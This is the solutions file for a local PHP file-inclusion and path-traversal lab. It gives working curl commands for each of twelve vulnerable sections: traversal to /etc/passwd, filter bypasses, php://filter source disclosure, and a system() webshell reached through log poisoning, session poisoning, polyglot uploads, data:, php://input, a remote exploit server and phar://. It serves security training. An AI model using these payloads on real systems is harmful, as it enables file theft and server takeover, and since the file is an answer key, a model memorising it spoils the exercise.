# Solutions · File inclusion and path traversal (Cairn)

Spoilers. Flags are random for every new container, so this file shows how each key is read.
`tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8260` · Exploit server: `http://localhost:8261`

```bash
cd "$(mktemp -d)"
B=http://127.0.0.1:8260
PAYLOAD='<?php system($_GET[0]); ?>'
```

The commands write a few small files, so they start in a scratch folder.

`PAYLOAD` has no quotes inside on purpose: logs and session files escape them.

| # | Section | The code | What gets the key |
|---|---------|----------|-------------------|
| 1 | Trail guide | `readfile('pages/' . $page)` | `../` |
| 2 | Map sheets | refuses `..`, then `readfile($sheet)` | an absolute path |
| 3 | Welcome | removes `../` once | `....//` |
| 4 | Mountain huts | refuses `..` and `/`, then decodes again | double encoding |
| 5 | Gear lists | the path must start with the lists' folder | the folder, then `../` |
| 6 | Newsletter | `include($issue . '.php')` | `php://filter` |
| 7 | Visitor statistics | `include('reports/' . $report)` | the access log |
| 8 | Badges | `include('badges/' . $badge)` | the session file |
| 9 | Summit photos | `include('albums/' . $album)` + an upload | a GIF with PHP in it |
| 10 | Seasons | `include($theme)`, remote includes on, no http/ftp | `data:` or `php://input` |
| 11 | Partner noticeboards | `include($from)`, http(s) only | the exploit server |
| 12 | Postcards | `include($card . '.php')`, eight wrappers refused + an upload | `phar://` |

---

## 1 · Trail guide

```bash
curl -s -G $B/guide --data-urlencode 'page=../secret.txt'
curl -s -G $B/guide --data-urlencode 'page=../../../../etc/passwd'
```

## 2 · Map sheets

```bash
curl -s -G $B/maps --data-urlencode 'sheet=/srv/cairn/maps/secret.txt'
```

The section moves into `sheets/` and opens the name. A name that starts with `/` does not
care where the section is.

## 3 · Welcome

```bash
curl -s -G $B/lang --data-urlencode 'lang=....//secret.txt'
```

`str_replace('../', '', $lang)` runs once. Taking the `../` out of the middle of `....//`
leaves `../`.

## 4 · Mountain huts

```bash
curl -s "$B/huts?hut=%252e%252e%252fsecret.txt"
```

PHP decodes the address once: the check sees `%2e%2e%2fsecret.txt`, with no dot-dot and no
slash in it. Then the code calls `urldecode()` again and opens `huts/../secret.txt`.

## 5 · Gear lists

```bash
curl -s -G $B/gear --data-urlencode 'list=/srv/cairn/gear/lists/../secret.txt'
```

## 6 · Newsletter

```bash
curl -s -G $B/news --data-urlencode 'issue=php://filter/convert.base64-encode/resource=config' \
  | grep -oE '[A-Za-z0-9+/]{40,}={0,2}' | base64 --decode
```

`?issue=config` includes `config.php`: PHP runs it, a variable is set, nothing is printed.
Through the filter the file arrives as base64, which is not PHP, so `include` prints it.

## 7 · Visitor statistics

```bash
curl -s -o /dev/null -A "$PAYLOAD" $B/
curl -s -G $B/stats --data-urlencode 'report=../../../../var/log/cairn/access.log' --data-urlencode '0=ls'
curl -s -G $B/stats --data-urlencode 'report=../../../../var/log/cairn/access.log' --data-urlencode '0=cat key-*.txt'
```

The first request leaves a line in the web server's log with the PHP code as the browser's
name. The section includes the log, PHP runs the code, and `0` is the command. The section
cannot open `/etc/passwd` (`open_basedir`), but commands are not bound by that.

## 8 · Badges

```bash
curl -s -c jar -o /dev/null $B/badges --data-urlencode "name=$PAYLOAD"
S=$(awk '$6=="PHPSESSID"{print $7}' jar)
curl -s -b jar -G $B/badges --data-urlencode "badge=../../../../var/lib/cairn/sessions/sess_$S" --data-urlencode '0=cat key-*.txt'
```

The session file reads `name|s:26:"<?php system($_GET[0]); ?>";`. Everything outside the PHP
tags is printed as it is, and what is inside runs.

## 9 · Summit photos

```bash
printf 'GIF89a%s' "$PAYLOAD" > cairn.gif
N=$(curl -s -o /dev/null -w '%{redirect_url}' -F 'picture=@cairn.gif' $B/photos | sed 's/.*added=//')
curl -s -G $B/photos --data-urlencode "album=../uploads/$N" --data-urlencode '0=cat key-*.txt'
```

The upload checks the extension and the first bytes. `/photos/uploads/<name>` serves the file
as a picture and never runs it: it is the album's `include` that does.

## 10 · Seasons

```bash
curl -s -G $B/themes --data-urlencode "theme=data:text/plain,$PAYLOAD" --data-urlencode '0=cat key-*.txt'
curl -s "$B/themes?theme=php://input&0=cat%20key-*.txt" --data "$PAYLOAD"
```

## 11 · Partner noticeboards

```bash
curl -s -o /dev/null http://localhost:8261/_/save -d 'path=/notice.txt' --data-urlencode "body=$PAYLOAD"
curl -s -G $B/notices --data-urlencode 'from=http://localhost:8261/notice.txt' --data-urlencode '0=cat key-*.txt'
```

The exploit server answers with the code as text. The club's site fetches it and runs it as
its own.

## 12 · Postcards

```bash
printf '%s' "$PAYLOAD" > x.php
zip -q front.zip x.php && mv front.zip front.jpg
N=$(curl -s -o /dev/null -w '%{redirect_url}' -F 'picture=@front.jpg' $B/postcards | sed 's/.*picture=//')
curl -s -G $B/postcards --data-urlencode "card=phar://uploads/$N/x" --data-urlencode '0=cat key-*.txt'
```

`.php` is added, so the include can only reach files that end in `.php`, and the upload does
not take those. But `phar://uploads/<name>.jpg/x` + `.php` is the file `x.php` inside the
archive, and PHP reads zip and tar archives through `phar://` whatever they are called. The
list of refused wrappers has `zip:` in it and not `phar:`. A tar works the same:
`tar cf front.jpg x.php`.
